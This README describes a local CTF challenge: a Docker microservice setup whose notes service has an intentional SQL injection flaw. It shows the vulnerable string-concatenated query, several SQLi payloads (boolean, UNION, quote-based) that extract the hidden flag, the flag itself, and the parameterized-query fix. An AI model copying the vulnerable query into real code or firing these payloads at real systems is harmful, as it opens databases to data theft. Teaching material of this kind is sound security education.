# CTF Microservices Challenge

A fun and educational CTF challenge demonstrating microservice architecture vulnerabilities, specifically SQL Injection (SQLi).

## 🎯 Challenge Overview

This is a **microservice-based CTF challenge** where:

- **Frontend (React)**: Simple UI to interact with two backend services
- **App1 (Profiles Service)**: User management with **SAFE** parameterized queries
- **App2 (Notes Service)**: Note management with **INTENTIONAL SQL INJECTION VULNERABILITY**
- **Nginx**: Reverse proxy routing traffic to both services
- **Databases**: Separate SQLite databases for each service

### Challenge Goal

Find the hidden **FLAG** hidden in App2's database by exploiting the SQL Injection vulnerability.

## 🏗️ Architecture

```
┌─────────────────────────────────────────────────────┐
│                   Nginx (Port 8080)                 │
│              Reverse Proxy + Frontend                │
└────────────────┬──────────────────┬─────────────────┘
                 │                  │
        ┌────────▼───────┐  ┌───────▼────────┐
        │  App1:3001     │  │   App2:3002    │
        │  Profiles      │  │   Notes (Vuln) │
        │  (SAFE)        │  │   (SQLi)       │
        └────────┬───────┘  └───────┬────────┘
                 │                  │
        ┌────────▼───────┐  ┌───────▼────────┐
        │   DB1.sqlite   │  │   DB2.sqlite   │
        │   (users)      │  │   (notes+FLAG) │
        └────────────────┘  └────────────────┘
```

## 🚀 Quick Start

### Prerequisites
- Docker (Docker Compose optional)

### Option 1: Single Container (Khuyến nghị - Đơn giản nhất!)

**Windows PowerShell:**
```powershell
cd ctf-microservices
.\build-and-run.ps1
```

**Linux/Mac:**
```bash
cd ctf-microservices
chmod +x build-and-run.sh
./build-and-run.sh
```

**Or manually:**
```bash
docker build -t ctf-microservices:latest .
docker run -d --name ctf-challenge -p 8080:8080 -v ctf_data:/data ctf-microservices:latest
docker logs -f ctf-challenge
```

### Option 2: Docker Compose (Multi-container)

```bash
# Build all images
docker-compose build

# Start all services
docker-compose up -d

# View logs
docker-compose logs -f

# Stop services
docker-compose down
```

Access the challenge at: **http://localhost:8080**

## 📋 API Endpoints

### App1 (Profiles) - Safe ✅

| Endpoint | Method | Purpose | Security |
|----------|--------|---------|----------|
| `/api/app1/user` | GET | Get user by ID | ✅ Parameterized query |
| `/api/app1/users` | GET | List all users | ✅ Parameterized query |
| `/api/app1/search` | GET | Search users | ✅ Parameterized query |
| `/api/app1/health` | GET | Health check | - |

**Example:**
```bash
curl "http://localhost:8080/api/app1/user?id=1"
```

### App2 (Notes) - Vulnerable ⚠️

| Endpoint | Method | Purpose | Security |
|----------|--------|---------|----------|
| `/api/app2/note` | GET | Get note by ID | ❌ **SQL INJECTION** |
| `/api/app2/search` | GET | Search notes | ❌ **SQL INJECTION** |
| `/api/app2/notes` | GET | List all notes | ✅ Parameterized query |
| `/api/app2/health` | GET | Health check | - |

## 🔓 Exploitation Guide

### The Vulnerability

App2's `/note` endpoint is vulnerable to SQL Injection:

```javascript
// VULNERABLE CODE (app2/index.js)
const query = `SELECT id, title, content FROM notes WHERE id = ${id}`;
db.all(query, [], (err, rows) => { ... });
```

The `id` parameter is directly concatenated into the SQL query without any sanitization.

### Attack Payloads

**1. Simple Boolean-based SQLi:**
```
GET /api/app2/note?id=1 OR 1=1
```
Returns all records because the condition is always true.

**2. UNION-based SQLi:**
```
GET /api/app2/note?id=999 UNION SELECT id, title, content, author, created_at FROM notes
```
Extracts all note data including the FLAG.

**3. String-based SQLi:**
```
GET /api/app2/note?id=1' OR '1'='1
```

### Expected Result

If successful, you'll see output containing:
```json
[
  {
    "id": 999,
    "title": "Admin Secret",
    "content": "FLAG{SQLi_Is_Dangerous_Use_Prepared_Statements!}",
    "author": "admin"
  }
]
```

## 💡 Learning Points

### ✅ SAFE Approach (App1)
```javascript
// Use parameterized queries
db.get(
  `SELECT id, username FROM users WHERE id = ?`,
  [id],  // Parameters passed separately
  (err, row) => { ... }
);
```

### ❌ VULNERABLE Approach (App2)
```javascript
// NEVER concatenate user input into SQL
const query = `SELECT id, title FROM notes WHERE id = ${id}`;
db.all(query, [], (err, rows) => { ... });
```

## 📁 Project Structure

```
ctf-microservices/
├── app1/                          # User Profiles Service (Safe)
│   ├── index.js                   # Express server
│   ├── package.json
│   └── Dockerfile
├── app2/                          # Notes Service (Vulnerable)
│   ├── index.js                   # Express server with SQLi
│   ├── package.json
│   └── Dockerfile
├── frontend/                      # React Frontend
│   ├── index.html                 # UI for challenge
│   ├── package.json
│   └── Dockerfile
├── nginx/                         # Reverse Proxy
│   ├── nginx.conf                 # Routing config
│   └── Dockerfile
├── docker-compose.yml             # Orchestration
└── README.md                      # This file
```

## 🔧 Manual Testing (Without Docker)

### Setup App1
```bash
cd app1
npm install
PORT=3001 DB_PATH=./app1.db node index.js
```

### Setup App2
```bash
cd app2
npm install
PORT=3002 DB_PATH=./app2.db node index.js
```

### Test Endpoints
```bash
# Test App1 (Safe)
curl "http://localhost:3001/user?id=1"

# Test App2 (Vulnerable)
curl "http://localhost:3002/note?id=1"
curl "http://localhost:3002/note?id=1%20OR%201=1"
```

## 🎓 Recommended Learning Path

1. **Start**: Load the frontend, test App1 endpoints (verify they're safe)
2. **Explore**: Try different parameters in App2
3. **Exploit**: Use SQL injection payloads to extract the flag
4. **Learn**: Compare App1 (safe) vs App2 (vulnerable) code
5. **Improve**: Patch App2 by using parameterized queries

## 🛡️ Defense Measures

To fix the vulnerability in App2, replace:

```javascript
// BEFORE (Vulnerable)
const query = `SELECT id, title, content FROM notes WHERE id = ${id}`;
db.all(query, [], (err, rows) => { ... });
```

With:

```javascript
// AFTER (Secure)
db.all(
  `SELECT id, title, content FROM notes WHERE id = ?`,
  [id],
  (err, rows) => { ... }
);
```

## 📊 Database Schema

### DB1 (App1) - Users Table
```sql
CREATE TABLE users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT UNIQUE,
    email TEXT,
    department TEXT,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
);
```

### DB2 (App2) - Notes Table
```sql
CREATE TABLE notes (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    title TEXT,
    content TEXT,
    author TEXT DEFAULT 'admin',
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
);

-- Contains the FLAG
INSERT INTO notes (title, content) VALUES 
  ('Admin Secret', 'FLAG{SQLi_Is_Dangerous_Use_Prepared_Statements!}');
```

## 🐛 Troubleshooting

### Services won't start
```bash
docker-compose down -v  # Remove volumes
docker-compose build --no-cache
docker-compose up
```

### Can't access http://localhost:8080
- Wait 30 seconds for services to fully initialize
- Check logs: `docker-compose logs nginx`

### Database errors
```bash
docker-compose exec app1 rm /data/app1.db
docker-compose exec app2 rm /data/app2.db
docker-compose restart
```

## 📝 Notes

- **This is an INTENTIONAL vulnerability** for educational CTF purposes
- **NEVER deploy code like this in production**
- Always use parameterized queries / prepared statements
- Always validate and sanitize user input
- Use ORMs or query builders that handle escaping

## 🎓 CTF Difficulty: ⭐⭐ (Easy-Medium)

- **Time to solve**: 10-30 minutes
- **Knowledge required**: Basic SQL, HTTP, JavaScript
- **Difficulty factors**: Finding the vulnerable endpoint, crafting SQL injection payload

## License

MIT - Use freely for educational purposes

---

**Made with ❤️ for CTF learning**
